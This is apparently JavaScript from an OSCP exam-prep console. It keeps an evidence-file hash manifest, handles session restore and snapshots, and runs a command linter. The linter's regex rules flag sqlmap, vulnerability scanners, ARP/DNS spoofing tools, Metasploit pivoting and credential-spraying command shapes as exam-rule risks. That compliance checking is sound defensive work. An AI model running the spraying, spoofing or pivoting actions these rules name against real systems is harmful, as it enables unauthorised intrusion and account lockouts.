function bytes(n){if(n<1024)return n+' B';if(n<1048576)return(n/1024).toFixed(1)+' KB';return(n/1048576).toFixed(1)+' MB'}
function hex(buf){return[...new Uint8Array(buf)].map(b=>b.toString(16).padStart(2,'0')).join('')}
async function hashFile(file){return hex(await crypto.subtle.digest('SHA-256',await file.arrayBuffer()))}
async function addVaultFiles(files){
 const targetId=$('#vaultTarget').value||activeTargetId,kind=$('#vaultKind').value,note=$('#vaultNote').value.trim();
 for(const file of files){
  try{
   if(file.size>50*1024*1024){toast('Skip kiya '+file.name+' — 50 MB se zyada hai, browser me hash karne ke liye bahut badi hai');continue}
   const sha=await hashFile(file);
   const existing=evidenceVault.find(x=>x.sha256===sha&&x.targetId===targetId);
   if(existing){toast(`Pehle se registered hai: ${file.name} — register hua tha ${new Date(existing.addedAt).toLocaleString()}`);document.getElementById('vault-'+existing.id)?.scrollIntoView({block:'center'});continue}
   /* #858: same name, different bytes — two exports of one name need a choice. */
   if(evidenceVault.some(x=>x.name===file.name&&x.targetId===targetId&&x.sha256!==sha))toast(`Wahi naam, alag bytes: ${file.name} — kaunsa export current hai?`);
   evidenceVault.push({id:crypto.randomUUID?crypto.randomUUID():Date.now()+'-'+Math.random(),targetId,kind,note,name:file.name,size:file.size,type:file.type||'',lastModified:file.lastModified||0,sha256:sha,addedAt:Date.now(),ipVisible:false,proofVisible:false,originalLocation:false});
   const t=targets.find(x=>x.id===targetId);if(t)logEvent(t,'evidence',`Evidence registered ho gaya: ${file.name} (${kind})`);
  }catch(e){toast(`Hash fail ho gaya: ${file.name}`)}
 }
 saveTargets();saveVault();
}
function renderVaultSelectors(){
 const opts=targets.map(t=>`<option value="${esc(t.id)}">${esc(targetLabel(t))}</option>`).join('');['vaultTarget'].forEach(id=>{const s=$('#'+id);if(s){s.innerHTML=opts||'<option value="">Koi target nahi</option>';s.value=activeTargetId||targets[0]?.id||''}});
}
function renderVault(){
 const body=$('#vaultBody'),stats=$('#vaultStats');if(!body||!stats)return;
 /* #533: the vault is a manifest, not a backup — say so where files are
    registered, so a restore on a new machine is never mistaken for one. */
 let warn=$('#vaultManifestWarning');
 if(!warn){
  warn=document.createElement('div');warn.id='vaultManifestWarning';warn.className='tiny';
  warn.style.cssText='margin:8px 0;padding:8px;border:1px solid var(--warn,#a80);border-radius:8px';
  warn.textContent='Sirf manifest hai — vault filename, metadata aur SHA-256 store karta hai, file ke bytes kabhi nahi. Registered files isi browser me rehti hain; session export/restore unhe move nahi karte. Originals sambhal ke rakho.';
  stats.before(warn);
 }
 const targetId=$('#vaultTarget')?.value||activeTargetId;const items=evidenceVault.filter(x=>!targetId||x.targetId===targetId);
 /* #859: banked rows lock their kind to the bank record. */
 let bankedNames=new Set();try{bankedNames=new Set(Object.values(safeStoredJSON(STORE+'bankChecklist',{})).filter(r=>r.screenshot&&r.submittedMatch!=='mismatch').map(r=>String(r.screenshot).toLowerCase()))}catch(_){}
 /* R2-953: rows banked without ever running the diff carry an "unverified
    diff" marker — their flags were never proven against shell output. */
 let unverifiedDiffNames=new Set();try{unverifiedDiffNames=new Set(Object.values(safeStoredJSON(STORE+'bankChecklist',{})).filter(r=>r.screenshot&&!r.submittedMatch).map(r=>String(r.screenshot).toLowerCase()))}catch(_){}
 stats.innerHTML=`<div class="health"><div class="healthBox"><div class="healthNum">${evidenceVault.length}</div><div class="tiny">kul files</div></div><div class="healthBox"><div class="healthNum">${items.length}</div><div class="tiny">selected target</div></div><div class="healthBox"><div class="healthNum">${items.filter(x=>x.kind==='local-proof'||x.kind==='proof').length}</div><div class="tiny">proof-class</div></div><div class="healthBox"><div class="healthNum">${bytes(items.reduce((n,x)=>n+x.size,0))}</div><div class="tiny">manifest total (files disk par rehti hain)</div></div></div>`;
 body.innerHTML=items.length?items.map(e=>{const locked=bankedNames.has(String(e.name||'').toLowerCase());const unverifiedDiff=unverifiedDiffNames.has(String(e.name||'').toLowerCase());return`<tr id="vault-${esc(e.id)}"><td><b>${esc(e.name)}</b><div class="tiny">${new Date(e.addedAt).toLocaleString()}</div>${unverifiedDiff?'<div class="tiny">⚠ diff nahi chala — flags unverified hain</div>':''}</td><td>${esc(targetLabel(targets.find(t=>t.id===e.targetId)))}</td><td><select class="vaultKindEdit" data-eid="${esc(e.id)}" ${locked?'disabled title="Bank ho gaya hai — kind bank record se match karne ke liye locked hai"':''}>${['enumeration','foothold','local-proof','privesc','proof','pivot','report','other'].map(k=>`<option ${k===e.kind?'selected':''}>${k}</option>`).join('')}</select></td><td>${bytes(e.size)}</td><td class="hash" title="Poora SHA-256 copy karne ke liye click karo" data-hash="${e.sha256}" style="cursor:pointer">${e.sha256.slice(0,18)}…</td><td><input class="vaultFlag" data-k="ipVisible" data-eid="${esc(e.id)}" type="checkbox" aria-label="IP visible hai: ${esc(e.name)}" ${e.ipVisible?'checked':''}></td><td><input class="vaultFlag" data-k="proofVisible" data-eid="${esc(e.id)}" type="checkbox" aria-label="Proof visible hai: ${esc(e.name)}" ${e.proofVisible?'checked':''}></td><td><input class="vaultFlag" data-k="originalLocation" data-eid="${esc(e.id)}" type="checkbox" aria-label="Original location: ${esc(e.name)}" ${e.originalLocation?'checked':''}></td><td><input class="vaultNoteEdit" data-eid="${esc(e.id)}" value="${esc(e.note||'')}" placeholder="note"></td><td><button class="btn bad vaultDel" data-eid="${esc(e.id)}">×</button></td></tr>`}).join(''):'<tr><td colspan="10" class="muted">Is target ke liye koi evidence registered nahi hai.</td></tr>';
 $$('.hash[data-hash]').forEach(x=>x.onclick=async()=>{const ok=await copyText(x.dataset.hash);setCopyStatus(x.closest('table')||x,ok,'SHA-256 copy ho gaya','Copy blocked — hash manually select karo');toast(ok?'SHA-256 copy ho gaya':'Copy blocked — hash manually select karo')}); /* #976 */
 $$('.vaultFlag').forEach(x=>x.onchange=()=>{const e=evidenceVault.find(y=>y.id===x.dataset.eid);e[x.dataset.k]=x.checked;saveVault()});
 $$('.vaultKindEdit').forEach(x=>x.onchange=()=>{const e=evidenceVault.find(y=>y.id===x.dataset.eid);e.kind=x.value;saveVault()});
 $$('.vaultNoteEdit').forEach(x=>x.onchange=()=>{const e=evidenceVault.find(y=>y.id===x.dataset.eid);e.note=x.value;saveVault()});
 $$('.vaultDel').forEach(x=>x.onclick=()=>{if(confirm('Ye manifest entry remove karun? Disk par original file waise hi rahegi.')){evidenceVault=evidenceVault.filter(y=>y.id!==x.dataset.eid);saveVault()}});
}
$('#vaultTarget').onchange=()=>renderVault();
$('#vaultFiles').onchange=e=>addVaultFiles([...e.target.files]);
const vaultDrop=$('#vaultDrop');['dragenter','dragover'].forEach(ev=>vaultDrop.addEventListener(ev,e=>{e.preventDefault();vaultDrop.classList.add('drag')}));['dragleave','drop'].forEach(ev=>vaultDrop.addEventListener(ev,e=>{e.preventDefault();vaultDrop.classList.remove('drag')}));vaultDrop.addEventListener('drop',e=>addVaultFiles([...e.dataTransfer.files]));
function vaultManifestMarkdown(targetId=''){
 const items=evidenceVault.filter(x=>!targetId||x.targetId===targetId);
 let bank={};try{bank=safeStoredJSON(STORE+'bankChecklist',{})}catch(_){}
 const bankByShot={};for(const r of Object.values(bank))if(r.screenshot)bankByShot[String(r.screenshot).toLowerCase()]=r;
 const bankBySha={};for(const r of Object.values(bank))if(r.vaultSha256)bankBySha[String(r.vaultSha256).toLowerCase()]=r; /* #911: match by hash when the file was renamed after banking */
 return `# OSCP Evidence Manifest\n\nGenerated: ${new Date().toISOString()}\n\n`+items.map(e=>{const byName=bankByShot[String(e.name||'').toLowerCase()],b=byName||bankBySha[String(e.sha256||'').toLowerCase()],bySha=!byName&&!!b;const banked=b&&b.submittedMatch!=='mismatch';/* R2-859: flag a vault kind that disagrees with the bank flag type. The mapping is conservative — only the two exact pairs are checked (local/ad-local → local-proof, proof/ad-proof → proof); ad-dc has no vault kind and is never flagged. */const kindForFlag={'local':'local-proof','ad-local':'local-proof','proof':'proof','ad-proof':'proof'};const expectKind=b?kindForFlag[b.flagType]:null;const kindMismatch=banked&&expectKind&&e.kind!==expectKind;const diffNote=banked&&!b.submittedMatch?' (diff not run — flags unverified)':'';return `## ${e.name}\n- Target: ${targetLabel(targets.find(t=>t.id===e.targetId))}\n- Kind: ${e.kind}\n- Size: ${e.size} bytes\n- SHA-256: \`${e.sha256}\`\n- IP visible confirmed: ${e.ipVisible?'yes':'no'}\n- Proof visible confirmed: ${e.proofVisible?'yes':'no'}\n- Original-location context confirmed: ${e.originalLocation?'yes':'no'}\n- Banked as: ${banked?(b.flagType||'unknown')+' — '+(b.points??0)+' pt'+((b.points??0)===1?'':'s')+(bySha?' (renamed since banking — was '+b.screenshot+')':'')+diffNote:(b?'MISMATCH — re-verify (submitted value did not match shell output)':'not banked')}${kindMismatch?'\n- Kind check: ⚠ MISMATCH — vault kind \''+e.kind+'\' but banked as \''+b.flagType+'\' — re-check before submitting':''}\n- Note: ${e.note||''}\n`}).join('\n');
}
$('#exportVaultManifest').onclick=()=>downloadText('OSCP-evidence-manifest.md',vaultManifestMarkdown(),'text/markdown');

function reportEvidenceHTML(t){
 const items=evidenceVault.filter(e=>e.targetId===t?.id);if(!items.length)return'<div class="muted">Is target ke liye koi evidence file registered nahi hai.</div>';
 return items.map(e=>`<div class="favorite"><div><b>${esc(e.name)}</b><div class="tiny">${esc(e.kind)} · SHA-256 ${esc(e.sha256.slice(0,16))}…</div></div><div>${e.ipVisible?'<span class="evidenceBadge ok">IP ✓</span>':'<span class="evidenceBadge miss">IP ?</span>'} ${e.proofVisible?'<span class="evidenceBadge ok">proof ✓</span>':'<span class="evidenceBadge miss">proof ?</span>'}</div></div>`).join('');
}
function renderReportEvidenceManifest(){const root=$('#reportEvidenceManifest'),t=activeTarget();if(root)root.innerHTML=reportEvidenceHTML(t)}
const v9ReportMarkdownBase=reportMarkdown;
reportMarkdown=function(t){
 const base=v9ReportMarkdownBase(t),items=evidenceVault.filter(e=>e.targetId===t.id);
 if(!items.length)return base;
 return base+`\n\n## Evidence File Manifest\n\n${items.map(e=>`- **${e.name}** — ${e.kind} — SHA-256 \`${e.sha256}\` — IP visible: ${e.ipVisible?'yes':'no'} — proof visible: ${e.proofVisible?'yes':'no'} — note: ${e.note||''}`).join('\n')}\n`;
}
const v9RenderReportBase=renderReport;
renderReport=function(){v9RenderReportBase();renderReportEvidenceManifest()};

/* Session payload extension + restore */
const v9SessionPayloadBase=sessionPayload;
sessionPayload=function(includeSecrets=false){
 boardConfig={...boardConfig};const o=v9SessionPayloadBase(includeSecrets);o.app='OSCP-V9';o.version=9;o.boardConfig=boardConfig;o.evidenceVault=evidenceVault;return o;
}
function clearSessionSecretsForRestore(){sessionSecrets={};sessionCredentialSecrets={};sessionOnlyTargetIds.clear();sessionOnlyCredIds.clear()}
function restoreV9Payload(o){
 if(!o||!Array.isArray(o.targets))throw new Error('targets missing hain');
 targets=o.targets.map(t=>upgradeV8Target(upgradeTarget(t)));
 credentials=Array.isArray(o.credentials)?o.credentials.map(c=>({...c,checks:c.checks||{}})):[];
 favorites=Array.isArray(o.favorites)?o.favorites:[];
 evidenceVault=Array.isArray(o.evidenceVault)?o.evidenceVault:[];
 boardConfig=o.boardConfig||{rawPlanningTarget:null};
 settings={...defaultSettings,...(o.settings||{}),PASSWORD:o.settings?.PASSWORD||''};safeStoreSet(STORE+'settings',JSON.stringify(settings));
 preflightData=o.preflight||null;
 activeTargetId=o.activeTargetId&&targets.some(t=>t.id===o.activeTargetId)?o.activeTargetId:(targets[0]?.id||'');
 // A restore is a state replacement, not a merge. Clear session-only secret maps first
 // so secret-free snapshots/imports cannot inherit stale credentials from old IDs.
 clearSessionSecretsForRestore();
 /* #1000: a successful restore must delete what the payload does not carry
   (timers, strategy progress, rule lock, nav) — else restore is a merge. */
 const nonPayloadKeys=['stuckTimer','evidenceTimer','evidenceTimerLog','windowsStrategy','adFastPath','adEdgePlanner','credentialRoute','rubeusRoute','accessLadder','linuxStrategy','adWinningSteps','examRuleLock','view_scrolls','last_view','guardConfig','expertPrefs','freshness','preExam','autosnapshots'];
 /* 'settings' is NOT in this list: it is written from the payload/defaults
    two statements above, and verifyPersistence requires the key whenever
    the live settings are non-empty — deleting it made every restore fail
    verification ("persistence verification failed for settings") and the
    rollback fail too (import-safety browser smoke, file mode). */
 for(const k of nonPayloadKeys)safeStoreRemove(STORE+k);
 try{if(window.OSCP_STUCK_RESET?.reset)window.OSCP_STUCK_RESET.reset()}catch(e){}
 /* #513/#526/#527: payload-carried state is restored, not cleared. */
 if(o.lastExamStart)safeStoreSet(STORE+'lastExamStart',JSON.stringify(o.lastExamStart));else safeStoreRemove(STORE+'lastExamStart');
 if(o.credTested&&typeof o.credTested==='object')safeStoreSet(STORE+'credTested',JSON.stringify(o.credTested));else safeStoreRemove(STORE+'credTested');
 if(o.bankChecklist&&typeof o.bankChecklist==='object')safeStoreSet(STORE+'bankChecklist',JSON.stringify(o.bankChecklist));else safeStoreRemove(STORE+'bankChecklist');
 if(Array.isArray(o.stuckLog))safeStoreSet(STORE+'stuckLog',JSON.stringify(o.stuckLog));else safeStoreRemove(STORE+'stuckLog');
 /* #514: `oscp:` keys the payload does not carry are deleted (tab-claim
   excluded — live multi-tab coordination, not user state). */
 if(o.oscpColon&&typeof o.oscpColon==='object'){
  try{
   for(let i=localStorage.length-1;i>=0;i--){const k=localStorage.key(i);if(k&&k.startsWith('oscp:')&&k!=='oscp:tab-claim:v34'&&!(k in o.oscpColon))safeStoreRemove(k)}
   for(const [k,v] of Object.entries(o.oscpColon))safeStoreSet(k,String(v));
  }catch(e){}
 }
 
 targets.forEach(t=>{if(t.creds)sessionSecrets[t.id]=t.creds;if(!persistSecrets)t.creds=''});
 credentials.forEach(c=>{if(c.secret)sessionCredentialSecrets[c.id]=c.secret;if(!persistSecrets)c.secret=''});
 safeStoreSet(STORE+'boardConfig',JSON.stringify(boardConfig));
 saveTargets();saveOps();saveVault();renderSettings();renderPlaceholders();prepareCode();renderAllV9();
}
/* Normal session import is validated before mutation and restored through the current restore chain. */

/* Session import size guard. Encrypted Session Backup removed 13 Dec 2026 at the
   user's request ("itni koi sensitive cheez nhi hai ki mai encrypt kar k rakhu");
   the plain secret-free session export/import above remains. */
const MAX_IMPORT_FILE_BYTES=50_000_000;
const MAX_TEXT_INTAKE_CHARS=10_000_000;
function assertImportFileSize(file,label='backup'){
 if(!file||!Number.isFinite(+file.size))return true;
 if(+file.size>MAX_IMPORT_FILE_BYTES)throw new Error(`${label} bahut bada hai (${Math.ceil(+file.size/1_000_000)} MB). ${MAX_IMPORT_FILE_BYTES/1_000_000} MB se badi file import nahi hogi, taaki ye offline console safe rahe.`);
 return true;
}

/* Secret-free autosnapshots */
function snapshotPayload(){
 const o=sessionPayload(false);o.preflight=null;return o;
}
function snapshotNow(reason='manual'){
 try{
  const snap={id:Date.now()+'-'+Math.random().toString(16).slice(2),at:Date.now(),reason,kind:/^before/.test(String(reason||''))?'safety':'routine',payload:snapshotPayload()};
  const isPre=s=>/^before/.test(String(s?.reason||''));
  const dropOldest=n=>{let i=n.length-1;for(let j=n.length-1;j>=0;j--){if(!isPre(n[j])){i=j;break}}return n.splice(i,1)[0]};
  let next=[snap,...autosnapshots];const dropped=[];
  while(next.length>8)dropped.push(dropOldest(next));
  let saved=false;while(next.length&&!saved){saved=safeStoreSet(STORE+'autosnapshots',JSON.stringify(next));if(!saved)dropped.push(dropOldest(next))}if(!saved)throw new Error('Storage me likhna fail ho gaya');autosnapshots=next;lastSnapshotAt=snap.at;safeStoreSet(STORE+'lastSnapshotAt',String(lastSnapshotAt));v9Dirty=false;renderSnapshots();if(dropped.length)toast('Restore point save ho gaya; sabse purana snapshot hata diya gaya'+(dropped.length===1?'':'s')+': '+dropped.map(s=>s.reason+' @ '+new Date(s.at).toLocaleTimeString()).join('; '));return snap;
 }catch(e){toast('Autosnapshot fail ho gaya — browser storage full ho sakta hai');return false}
}
function renderSnapshots(){
 const root=$('#snapshotList');if(!root)return;root.innerHTML=autosnapshots.length?autosnapshots.map(s=>`<div class="snapshot"><div class="row" style="justify-content:space-between"><div><div class="snapshotTitle">${new Date(s.at).toLocaleString()}</div><div class="snapshotMeta">${esc(s.reason)} · ${(s.payload.targets||[]).length} targets · ${(s.payload.credentials||[]).length} credentials · dedicated secrets excluded hain</div></div><div><button class="btn snapRestore" data-sid="${esc(s.id)}">Restore karo</button><button class="btn bad snapDelete" data-sid="${esc(s.id)}" title="Recovery snapshot delete karo">Delete karo</button></div></div></div>`).join(''):'<div class="muted">Abhi koi autosnapshot nahi hai.</div>';
 $$('.snapRestore').forEach(b=>b.onclick=()=>{const s=autosnapshots.find(x=>x.id===b.dataset.sid);if(s&&confirm('Ye secret-field-free snapshot restore karun? Current state replace ho jayega.')){try{const pre=snapshotNow('snapshot restore se pehle');if(pre===false){alert('Tumhara current state save nahi ho saka — restore rok diya gaya, kuch change nahi hua.');return}assertRestorableBackup(s.payload);restoreV9Payload(s.payload);toast('Snapshot restore ho gaya')}catch(err){alert('Snapshot kharab hai — restore ruk gaya: '+err.message)}}});
 $$('.snapDelete').forEach(b=>b.onclick=()=>{const s=autosnapshots.find(x=>x.id===b.dataset.sid);if(!s||!confirm('Ye recovery snapshot delete karun? Ise undo nahi kar sakte.'))return;autosnapshots=autosnapshots.filter(x=>x.id!==b.dataset.sid);safeStoreSet(STORE+'autosnapshots',JSON.stringify(autosnapshots));renderSnapshots();});
}
$('#manualSnapshot').onclick=()=>{snapshotNow('manual');toast('Restore point ban gaya')};

/* Mark dirty when V9 state changes without snapshotting every keystroke. */
const v9SaveTargetsBase=saveTargets;
saveTargets=function(){v9SaveTargetsBase();v9Dirty=true};
const v9SaveOpsBase=saveOps;
saveOps=function(){v9SaveOpsBase();v9Dirty=true};

setInterval(()=>{if(v9Dirty&&Date.now()-lastSnapshotAt>5*60*1000)snapshotNow('5-minute autosave')},60*1000);
document.addEventListener('visibilitychange',()=>{if(document.visibilityState==='hidden'&&v9Dirty&&Date.now()-lastSnapshotAt>2*60*1000)snapshotNow('page hidden hua')});
window.addEventListener('beforeunload',()=>{if(v9Dirty&&Date.now()-lastSnapshotAt>2*60*1000)snapshotNow('unload se pehle')});

/* Session health */
function sessionHealthData(){
 const ids=new Set(targets.map(t=>t.id)),dupeTargets=targets.length-ids.size,orphCred=credentials.filter(c=>c.sourceTarget&&!ids.has(c.sourceTarget)).length,orphEv=evidenceVault.filter(e=>e.targetId&&!ids.has(e.targetId)).length,noIp=targets.filter(t=>!t.ip).length;
 return {dupeTargets,orphCred,orphEv,noIp};
}
function renderSessionHealth(){
 const root=$('#sessionHealth');if(!root)return;const h=sessionHealthData(),issues=h.dupeTargets+h.orphCred+h.orphEv+h.noIp;
 root.innerHTML=`<div class="healthBox"><div class="healthNum">${targets.length}</div><div class="tiny">targets</div></div><div class="healthBox"><div class="healthNum">${credentials.length}</div><div class="tiny">credential records</div></div><div class="healthBox"><div class="healthNum">${evidenceVault.length}</div><div class="tiny">evidence manifest entries</div></div><div class="healthBox"><div class="healthNum">${issues}</div><div class="tiny">data-health issue(s)</div></div>`;
 if(issues)root.innerHTML+=`<div class="opsSpan12 muted">Issues: duplicate target IDs ${h.dupeTargets}; orphan credentials ${h.orphCred}; orphan evidence ${h.orphEv}; bina IP wale targets ${h.noIp}.</div>`;
}

/* R2 #476 (3 Dec 2026): the v8 → v9 legacy migration block was deleted —
   state-migration.js runs first and already migrates v8 state to v16. */

function renderAllV9(){
 renderAllV8();renderAnalyzerTarget();renderAnalyzer();renderVaultSelectors();renderVault();renderReportEvidenceManifest();renderSnapshots();renderSessionHealth();
}
const v9SwitchView=switchView;
switchView=function(id){v9SwitchView(id);if(id==='analyzerView'){renderAnalyzerTarget();renderAnalyzer()}if(id==='vaultView'){renderVaultSelectors();renderVault()}if(id==='sessionView'){renderSnapshots();renderSessionHealth()}};

/* ===== V10 Scope Guard / Command Journal ===== */
window.__OSCP_CORE_STAGE__='v10';
let guardConfig=safeStoredRecord(STORE+'guardConfig',{entries:[],requireScope:true,checkPlaceholders:true,lhost:'',msfTargetId:''});
function normalizeGuardConfig(v){v=plainRecord(v)?v:{};return{entries:Array.isArray(v.entries)?v.entries.map(x=>String(x??'').trim()).filter(Boolean):[],requireScope:v.requireScope!==false,checkPlaceholders:v.checkPlaceholders!==false,lhost:typeof v.lhost==='string'?v.lhost:'',msfTargetId:typeof v.msfTargetId==='string'?v.msfTargetId:''}}
guardConfig=normalizeGuardConfig(guardConfig);
let journalPreview=[];const RULE_VERIFIED_DATE='2026-09-23';
function upgradeV10Target(t){t=upgradeV8Target(upgradeTarget(t));t.journal=Array.isArray(t.journal)?t.journal:[];return t}targets=targets.map(upgradeV10Target);const v10NewTargetBase=newTarget;newTarget=function(){return upgradeV10Target(v10NewTargetBase())};

/* R2 #476 (3 Dec 2026): the v9 → v10 legacy migration block was deleted —
   state-migration.js runs first and already migrates v9 state to v16. */

function parseIPv4(s){const a=s.split('.').map(Number);return a.length===4&&a.every(x=>Number.isInteger(x)&&x>=0&&x<=255)?a:null}function ipToInt(ip){const a=parseIPv4(ip);if(!a)return null;return (((a[0]<<24)>>>0)+(a[1]<<16)+(a[2]<<8)+a[3])>>>0}function ipInCidr(ip,cidr){const [base,bitsRaw]=cidr.split('/'),bits=+bitsRaw;if(!parseIPv4(ip)||!parseIPv4(base)||!Number.isInteger(bits)||bits<0||bits>32)return false;const mask=bits===0?0:(0xffffffff<<(32-bits))>>>0;return((ipToInt(ip)&mask)>>>0)===((ipToInt(base)&mask)>>>0)}
function normalizeScopeEntry(x){return String(x??'').trim().toLowerCase()}
function normalizedScope(){return(Array.isArray(guardConfig?.entries)?guardConfig.entries:[]).map(normalizeScopeEntry).filter(Boolean)}
function scopeEntryMatches(host){host=(host||'').replace(/^\[|\]$/g,'').toLowerCase();if(!host)return true;return normalizedScope().some(e=>{const x=e.toLowerCase();if(x.includes('/')&&parseIPv4(host))return ipInCidr(host,x);if(x===host)return true;if(x.startsWith('*.')&&host.endsWith(x.slice(1)))return true;return false})}
function isLocalCommandAddress(host){host=String(host||'').replace(/^\[|\]$/g,'').toLowerCase();if(!host)return false;if(['0.0.0.0','::','::1','localhost','240.0.0.1'].includes(host))return true;const ip=parseIPv4(host);return !!(ip&&ip[0]===127)}
function hostInScope(host){host=(host||'').replace(/^\[|\]$/g,'').toLowerCase();if(!host||scopeEntryMatches(host))return true;const alias=targets.find(t=>String(t?.host||'').trim().toLowerCase()===host);return !!(alias?.ip&&scopeEntryMatches(String(alias.ip).trim()))}
function extractCommandHosts(cmd){const ips=[...cmd.matchAll(/\b(?:\d{1,3}\.){3}\d{1,3}\b/g)].map(m=>m[0]).filter(parseIPv4),urls=[...cmd.matchAll(/https?:\/\/([^\/:\s'\"]+)/gi)].map(m=>m[1]),ssh=[...cmd.matchAll(/\b(?:ssh|scp|sftp)\s+(?:-[^\s]+\s+)*(?:[^@\s]+@)?([a-z0-9._-]+\.[a-z0-9._-]+|(?:\d{1,3}\.){3}\d{1,3})/gi)].map(m=>m[1]);return[...new Set([...ips,...urls,...ssh])]}
function unresolvedTokens(cmd){const pats=[/\$TARGET\b/gi,/\$IP\b/gi,/\$RHOST\b/gi,/\$LHOST\b/gi,/\$LPORT\b/gi,/\$TARGET_URL\b/gi,/\$LDAP_URI\b/gi,/\$MSSQL_TARGET\b/gi,/\$SSH_TARGET\b/gi,/\$IMPACKET_TARGET\b/gi,/\$DOMAIN\b/gi,/\$DC_IP\b/gi,/\$BASE_DN\b/gi,/\$DC\b/gi,/\$AUTH_USER\b/gi,/\$AUTH_PASS\b/gi,/\$TARGET_HOST\b/gi,/\$EDGE_TARGET\b/gi,/\$CONTROLLED_PRINCIPAL\b/gi,/\$CONTROLLED_COMPUTER\b/gi,/\$SCOPE_CIDR\b/gi,/\$USER\b/gi,/<OPEN_PORTS>/gi,/<TARGET>/gi,/<IP>/gi,/\{U\}/g,/\{P\}/g,/\bPASSWORD\b/g,/\bUSERNAME\b/g,/\bDC_IP\b/g,/\bDOMAIN\b/g,/\bUSER\b/g,/DC=domain,DC=local/gi,/\bdomain\.local\b/gi,/\bLHOST\b(?!\s*=)/g,/\bLPORT\b(?!\s*=)/g];const out=[];pats.forEach(r=>{const m=cmd.match(r);if(m)out.push(...m)});return[...new Set(out)]}
function explicitLhosts(cmd){const out=[];for(const m of cmd.matchAll(/\bLHOST\s*=\s*((?:\d{1,3}\.){3}\d{1,3})/gi))out.push(m[1]);return[...new Set(out)].filter(parseIPv4)}
function lintCommand(cmd){const issues=[],add=(sev,title,why,code)=>issues.push({sev,title,why,code}),low=cmd.toLowerCase(),hosts=extractCommandHosts(cmd);if(guardConfig.checkPlaceholders){const toks=unresolvedTokens(cmd);if(toks.length)add('block','Unresolved placeholder(s) hain',toks.join(', ')+' abhi bhi command me dikh rahe hain.','placeholder')}if(guardConfig.requireScope&&normalizedScope().length){const outside=hosts.filter(h=>h!==guardConfig.lhost&&!isLocalCommandAddress(h)&&!hostInScope(h));if(outside.length)add('block','Explicit destination configured scope ke bahar hai',outside.join(', '),'scope')}if(guardConfig.lhost){const ls=explicitLhosts(cmd).filter(x=>x!==guardConfig.lhost);if(ls.length)add('warn','LHOST configured callback se alag hai',`Configured: ${guardConfig.lhost}; command me: ${ls.join(', ')}.`,'lhost')}
 if(/\bsqlmap\b|\bsqlninja\b/.test(low))add('block','Automatic exploitation tool mila','Current OSCP+ guide me SQLmap/SQLninja-style automatic exploitation saaf mana hai.','rule-auto');
 if(/\b(nessus|openvas|nexpose|core impact|saint)\b/.test(low))add('block','Mass vulnerability scanner mila','Current OSCP+ guide me mass vulnerability scanners mana hain.','rule-scan');
 if(/\b(chatgpt|deepseek|gemini|ollama|openai\s+api|llm\s+chat)\b/.test(low))add('block','AI/LLM usage ka reference mila','Exam aur report likhne ke time AI/LLM chatbots mana hain.','rule-ai');
 if(/\bresponder\b/.test(low))add('warn','Responder rule-sensitive hai','Responder allowed example hai, lekin poisoning/spoofing mana hai. Check karo ki isse wo actions nahi hote.','rule-responder'); if(/\bkerbrute\b/.test(low))add('warn','Kerbrute lockout-sensitive hai','Account lockout policy review karne ke baad sirf evidence se bani user/password hypothesis validate karo; bina control ke spraying mat karo.','rule-kerbrute');
 if(/\b(?:hydra|medusa)\b/.test(low))add('warn','Online guessing lockout-sensitive hai','Lockout/rate-limit behavior review karne ke baad sirf chhoti evidence-derived shortlist use karo; agar kuch unstable lage ya unexpected failure aaye to ruk jao.','rule-online-guess');
 if(/\b(?:nxc|netexec|crackmapexec)\b[^\n]*(?:-u|--username)\s+(?:users?\.txt|\$USERS)\b[^\n]*(?:-p|--password)\s+(?:passwords?\.txt|\$SHORTLIST|\$PASS(?:WORDS)?)\b/i.test(cmd)||/\bkerbrute\b[^\n]*(?:passwordspray|bruteuser|bruteforce)\b/i.test(cmd))add('warn','Credential spraying/list auth mila','Lockout/rate-limit behavior check karne ke baad sirf evidence-derived chhota set use karo. Pehle recovered credential reuse aur one-host validation rakho.','rule-spray');
 if(/\b(?:coercer|petitpotam)\b/.test(low))add('warn','Coercion/relay workflow rule-sensitive hai','Current exam rules review karne ke baad sirf exact hypothesis ke liye use karo; prohibited spoofing/poisoning bilkul mat karo.','rule-coercion');
 if(/\b(nuclei)\b/.test(low))add('warn','Scanner automation rule-sensitive hai','OffSec ke rules me mass vulnerability scanners aur automatic exploitation mana hai. Check karo ki ye exact use current guide ke hisaab se manual hai aur mana nahi hai.','rule-nuclei');
 if(/\b(burp\s*pro|burpsuite[_ -]?pro|metasploit\s+pro|cobalt\s*strike)\b/.test(low))add('block','Commercial offensive tooling ka reference mila','Current OSCP+ restrictions me covered commercial offensive tools/services mana hain.','rule-commercial');
 if(/\b(arpspoof|dnsspoof|ettercap)\b|\b(?:arp|dns|nbns|ip)\s+spoof/.test(low))add('block','Spoofing/poisoning pattern mila','Current guide me IP/ARP/DNS/NBNS spoofing mana hai.','rule-spoof');
 const msfRestricted=/\bmsfconsole\b|\bmeterpreter\b|\buse\s+(?:exploit|auxiliary|post)\//.test(low),msfPivot=/\b(?:autoroute|socks_proxy|portfwd)\b|\broute\s+add\b/.test(low)&&/\b(?:meterpreter|msfconsole|use\s+)\b/.test(low);if(msfPivot)add('block','Metasploit pivoting pattern mila','Current OSCP+ FAQ ke hisaab se Metasploit pivoting ke liye use nahi kar sakte.','rule-msf-pivot');if(msfRestricted){const selected=targets.find(t=>t.id===guardConfig.msfTargetId);if(!selected)add('warn','Selected target ke bina restricted Metasploit functionality','Restricted Metasploit/Meterpreter ke liye ek target chuno — wahi tumhara committed target hoga.','rule-msf-target');else{const bad=hosts.filter(parseIPv4).filter(ip=>ip!==selected.ip&&ip!==guardConfig.lhost);if(bad.length)add('block','Restricted Metasploit command dusre target ki taraf ishara karta hai',`Selected target: ${selected.ip||targetLabel(selected)}; command me hai: ${bad.join(', ')}.`,'rule-msf-target');else add('info','Restricted Metasploit target configured hai',`Selected target: ${selected.ip||targetLabel(selected)}. Guide ke hisaab se, ye check use karte hi selected target committed ho jata hai.`,'rule-msf-info')}}if(!issues.length)add('good','Koi configured guard issue nahi mila','Ye sirf ek basic check hai; phir bhi scope, prerequisites aur current official guide verify karo.','ok');return{issues,hosts}}
function guardIssuesHTML(r){return r.issues.map(i=>`<div class="guardIssue ${i.sev}"><div class="row" style="justify-content:space-between"><b>${esc(i.title)}</b><span class="guardSev">${esc(i.sev)}</span></div><div class="tiny" style="margin-top:5px">${esc(i.why)}</div></div>`).join('')}
